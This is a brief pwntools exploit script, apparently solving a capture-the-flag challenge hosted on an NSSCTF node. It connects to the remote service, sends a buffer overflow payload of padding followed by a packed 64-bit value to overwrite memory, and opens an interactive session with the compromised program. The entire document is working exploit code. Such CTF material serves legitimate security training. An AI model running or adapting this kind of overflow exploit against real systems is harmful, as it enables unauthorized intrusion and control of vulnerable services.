from pwn import *
context(log_level = 'debug')

q = remote("node7.anna.nssctf.cn", "25136")
payload = b'a' * (0x30 - 0x4) + p64(0x41348000)
q.sendline(payload)
q.interactive()